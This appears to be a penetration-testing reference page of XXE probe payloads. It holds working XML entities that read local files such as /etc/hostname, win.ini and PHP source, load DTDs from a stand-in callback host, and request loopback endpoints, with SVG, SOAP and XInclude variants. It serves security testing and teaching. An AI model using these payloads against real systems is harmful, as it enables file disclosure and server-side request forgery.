---
title: XXE
description: >-
  XML entity and external-resource probes for file access, server-side requests, external DTD loading, and XML upload contexts.
icon: cubes
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XXE

## XXE — Entity Resolution & External Resources

{% hint style="info" %}
**What is XXE?**

XML External Entity injection happens when an XML parser resolves attacker-influenced external entities. The parser may read local resources or send network requests while processing a document. DTD loading, entity expansion, XInclude, and other resource-loading features are separate settings; one enabled feature does not imply the others are enabled.
{% endhint %}

<details open>

<summary>Internal Entity Expansion</summary>

Establish that the application parses XML and uses the element where the marker is placed. These controls do not request external resources.

{% code title="Plain XML marker" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<probe><value>XML_MARKER</value></probe>
```
{% endcode %}

{% code title="Expand a fixed internal entity" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker "XML_MARKER">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

Expansion proves internal entities are allowed, not that external resolution is enabled.

</details>

<details open>

<summary>Local File Resolution</summary>

The root element and insertion point must match the application's XML schema. File content also needs to be compatible with the surrounding XML.

{% code title="Read a Linux hostname through an entity" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker SYSTEM "file:///etc/hostname">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

{% code title="Read a Windows text file through an entity" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker SYSTEM "file:///C:/Windows/win.ini">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

{% code title="Transform PHP source before expansion" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

This is PHP-wrapper-specific and depends on the parser's resource loader. Base64 avoids XML metacharacters in the returned bytes.

</details>

<details open>

<summary>Network Resolution & Blind Callbacks</summary>

Use a callback endpoint returning a short XML-compatible marker or an empty external subset. A DNS event alone does not confirm entity content reached the response.

{% code title="Fetch marker text as an external entity" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker SYSTEM "https://callback.example/xxe/marker-01">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

{% code title="Load a controlled external DTD" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe SYSTEM "https://callback.example/xxe/probe-01.dtd">
<probe><value>XML_MARKER</value></probe>
```
{% endcode %}

The DTD endpoint can return an empty body; no data extraction is needed to confirm the request.

{% code title="Request an external parameter entity" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [
  <!ENTITY % remote SYSTEM "https://callback.example/xxe/probe-02.dtd">
  %remote;
]>
<probe><value>XML_MARKER</value></probe>
```
{% endcode %}

Parameter entity loading may be controlled separately from general external entity loading.

{% code title="Request a known loopback text endpoint" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE probe [<!ENTITY marker SYSTEM "http://127.0.0.1:8080/health">]>
<probe><value>&marker;</value></probe>
```
{% endcode %}

A request can occur even if response content later fails XML parsing.

</details>

<details open>

<summary>Other XML Entry Points</summary>

Match the application's supported document type. An image URL in SVG is external resource loading, not automatically an XXE vulnerability.

{% code title="Embed an entity in an SVG text node" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY marker SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="40">
  <text x="0" y="20">&marker;</text>
</svg>
```
{% endcode %}

Depends on the server-side SVG parser; browsers often restrict DTD processing.

{% code title="Embed an entity in a SOAP body" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [<!ENTITY marker SYSTEM "file:///etc/hostname">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><probe><value>&marker;</value></probe></soap:Body>
</soap:Envelope>
```
{% endcode %}

SOAP processors may reject DTDs before the application sees the document.

{% code title="XInclude text-resource check" overflow="wrap" %}
```xml
<probe xmlns:xi="http://www.w3.org/2001/XInclude">
  <value><xi:include href="file:///etc/hostname" parse="text"/></value>
</probe>
```
{% endcode %}

This requires a separate XInclude processing step; ordinary XML parsing does not perform it.

</details>

